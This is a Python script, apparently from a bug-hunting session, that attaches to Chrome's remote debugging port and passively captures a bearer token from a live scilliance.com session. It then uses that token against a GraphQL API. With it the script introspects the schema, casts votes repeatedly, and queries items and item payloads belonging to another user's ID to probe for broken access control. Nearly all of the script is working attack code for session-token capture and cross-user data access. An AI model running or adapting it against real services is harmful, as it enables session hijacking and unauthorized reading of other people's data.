"""Hunt round 5: feedbackItems(signal) + vote cycle, items(OTHER,30d) ->
itemPayloads chain, tasks narrow retry. Passive token."""
import json, time, urllib.request, urllib.error, sys, base64, datetime
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
socks = []
for t in mine:
    s = websocket.create_connection(t["webSocketDebuggerUrl"], timeout=10)
    s.settimeout(0.3)
    s.send(json.dumps({"id": 1, "method": "Network.enable", "params": {}}))
    socks.append(s)
tok = ""

def listen_token(seconds):
    global tok
    tok = ""
    end = time.time() + seconds
    while time.time() < end and not tok:
        for s in socks:
            try: raw = s.recv()
            except websocket.WebSocketTimeoutException: continue
            except Exception: continue
            try: m = json.loads(raw)
            except Exception: continue
            if m.get("method") != "Network.requestWillBeSent": continue
            req = (m.get("params") or {}).get("request") or {}
            for k, v in (req.get("headers") or {}).items():
                if k.lower() == "authorization" and v.lower().startswith("bearer "):
                    tok = v[7:]
            if tok: break
    return tok

print("passive listen...", flush=True)
assert listen_token(180), "no token"
for s in socks:
    try: s.close()
    except Exception: pass

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
sub = b64d(tok.split(".")[1]).get("sub")
print("sub:", sub, "exp-in:", b64d(tok.split(".")[1]).get("exp", 0) - int(time.time()), flush=True)
OTHER = "00185492-894c-4588-b1fa-dd6c72952397"
now = datetime.datetime.now(datetime.timezone.utc)
today = now.strftime("%Y-%m-%d")
d30 = (now - datetime.timedelta(days=30)).strftime("%Y-%m-%d")

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def gql(opname, query, variables=None, timeout=30):
    body = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    r = urllib.request.Request(GQL, data=body, method="POST",
                                 headers={"Content-Type": "application/json", "Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

def show(label, st, t, n=900):
    print(f"\n{label} -> {st} : {t[:n]}", flush=True)
    return t

def base_type_str(to):
    while to and to.get("kind") in ("NON_NULL", "LIST"):
        to = to.get("ofType") or {}
    return (to or {}).get("name")

def type_scalars(tname):
    q = 'query F { __type(name: "%s") { fields { name type { name kind ofType { name kind } } } } }' % tname
    st, t = gql("F", q)
    out = []
    try:
        for f in (json.loads(t)["data"]["__type"] or {}).get("fields") or []:
            if base_type_str(f["type"]) in ("String", "Int", "Float", "Boolean", "ID"):
                out.append(f["name"])
    except Exception:
        pass
    print(f"{tname} scalars: {out[:15]}", flush=True)
    return out

# feedback items (product=signal)
fb_scalars = type_scalars("FeedbackItem")
sel = " ".join([f for f in fb_scalars if f.lower() in ("id", "title", "votcount", "votecount", "viewerhasvoted", "status", "type", "createdat")][:8]) or "__typename"
q_fb = ("query FeedbackItems($product: String!, $limit: Int) { feedbackItems(product: $product, limit: $limit) "
        "{ viewerCanManage nextCursor items { " + sel + " } } }")
t_fb = show("feedbackItems(signal)", *gql("FeedbackItems", q_fb, {"product": "signal", "limit": 2}), 1200)
item_id = None
try:
    items = (json.loads(t_fb)["data"]["feedbackItems"]["items"]) or []
    if items:
        item_id = items[0].get("id")
        print("first feedback item:", items[0], flush=True)
except Exception:
    pass

if item_id:
    # vote cycle: vote -> read via vote response fields (same scalars) -> vote again (toggle check)
    q_vote = "mutation VoteFeedback($id: ID!) { voteFeedback(id: $id) { " + sel + " } }"
    show("voteFeedback #1", *gql("VoteFeedback", q_vote, {"id": item_id}), 700)
    show("voteFeedback #2 (toggle?)", *gql("VoteFeedback", q_vote, {"id": item_id}), 700)

# items other 30d
mi_scalars = type_scalars("MetricItem")
sel2 = " ".join(mi_scalars[:10]) or "__typename"
t_items = show("items(OTHER,30d)", *gql("Dyn",
    "query Dyn($filter: ItemFilter!, $limit: Int) { items(filter: $filter, limit: $limit) { totalCount nodes { " + sel2 + " } } }",
    {"filter": {"keycloakIds": [OTHER], "dateRange": [d30 + "T00:00:00Z", today + "T23:59:59Z"]}, "limit": 3}, timeout=90), 1500)
first_item = None
try:
    nodes = ((json.loads(t_items).get("data") or {}).get("items") or {}).get("nodes") or []
    if nodes:
        first_item = nodes[0].get("itemId") or nodes[0].get("id")
        print("first item node:", json.dumps(nodes[0])[:400], flush=True)
except Exception:
    pass

if first_item:
    # itemPayloads return discovery
    q = "query F { __type(name: \"Query\") { fields { name type { name kind ofType { name kind } } } } }"
    st, t = gql("F", q)
    rt = None
    try:
        for f in json.loads(t)["data"]["__type"]["fields"]:
            if f["name"] == "itemPayloads":
                rt = base_type_str(f["type"]); break
    except Exception:
        pass
    print("itemPayloads return type:", rt, flush=True)
    sel3 = "__typename"
    if rt:
        sc = type_scalars(rt)
        if sc: sel3 = " ".join(sc[:8])
    show("itemPayloads(OTHER item)", *gql("Dyn",
        "query Dyn($workspace: String, $itemIds: [String!]!) { itemPayloads(workspace: $workspace, itemIds: $itemIds) { " + sel3 + " } }",
        {"workspace": "", "itemIds": [str(first_item)]}, timeout=60), 1200)

# tasks narrow retry totalCount
show("tasks(dateRange today) totalCount", *gql("Dyn",
    "query Dyn($filter: TaskFilter!, $limit: Int) { tasks(filter: $filter, limit: $limit) { totalCount } }",
    {"filter": {"dateRange": [today + "T00:00:00Z", today + "T23:59:59Z"]}, "limit": 2}, timeout=90), 500)
print("\nDONE")
